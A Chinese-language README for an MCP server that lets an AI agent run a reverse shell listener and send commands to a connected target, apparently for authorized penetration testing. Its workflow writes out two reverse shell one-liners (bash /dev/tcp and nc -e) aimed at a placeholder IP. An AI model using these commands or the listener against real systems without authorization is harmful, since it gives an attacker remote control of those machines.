# 反向 Shell MCP

[English](README.md)

零依赖 MCP 服务（仅需 Python 3.10+ 标准库），为已授权测试维护一个反向
Shell 会话：在 TCP 端口监听、接受单个目标连接、转发命令与输出。当前
客户端断开前，额外连接会在监听 backlog 中排队等待。

## 工具

| 工具 | 参数 | 返回 |
|------|------|------|
| `reverse_shell_start_listener` | `port`（整数，1–65535） | 监听状态及目标可反弹连接的本机地址。 |
| `reverse_shell_stop_listener` | — | 确认信息；监听关闭、客户端断开。 |
| `reverse_shell_status` | — | 是否监听、端口、反弹地址、客户端地址。 |
| `reverse_shell_send_command` | `command`（字符串） | 命令输出，读到结束标记或 30 秒超时为止。 |
| `reverse_shell_disconnect` | — | 仅断开客户端；监听继续等待下一个连接。 |

## 在 PanghuSec 中接入

**设置 → 外部 MCP → 添加**，粘贴以下 JSON（替换为你的真实路径）：

```json
{
  "reverse-shell": {
    "command": "/absolute/path/to/PanghuSec/venv/bin/python3",
    "args": ["/absolute/path/to/PanghuSec/mcp-servers/reverse_shell/mcp_reverse_shell.py"],
    "description": "反向 Shell 监听与命令通道",
    "timeout": 60,
    "external_mcp_enable": true
  }
}
```

保存后点**启动**。其他 MCP 客户端同理：把 stdio 的 `command`/`args`
指向 Python 3.10+ 解释器与本脚本即可。

## 典型流程

1. `reverse_shell_start_listener(4444)`
2. 在已授权目标上反向连接，如
   `bash -i >& /dev/tcp/YOUR_IP/4444 0>&1` 或 `nc -e /bin/sh YOUR_IP 4444`。
3. `reverse_shell_send_command("id")`，随后持续交互。
4. `reverse_shell_disconnect` 只断客户端，或
   `reverse_shell_stop_listener` 全部关闭。

## 单独运行

```bash
python3 mcp-servers/reverse_shell/mcp_reverse_shell.py
```

进程随即在 stdin/stdout 上说 MCP 协议，不向 stdout 打印其他内容。

## 安全

- 仅用于已授权、隔离环境。
- 监听绑定 `0.0.0.0` 且无认证：任何能连到该端口的人都能挂上 Shell。
  请用防火墙或实验室网络限制访问，用完及时停止监听。
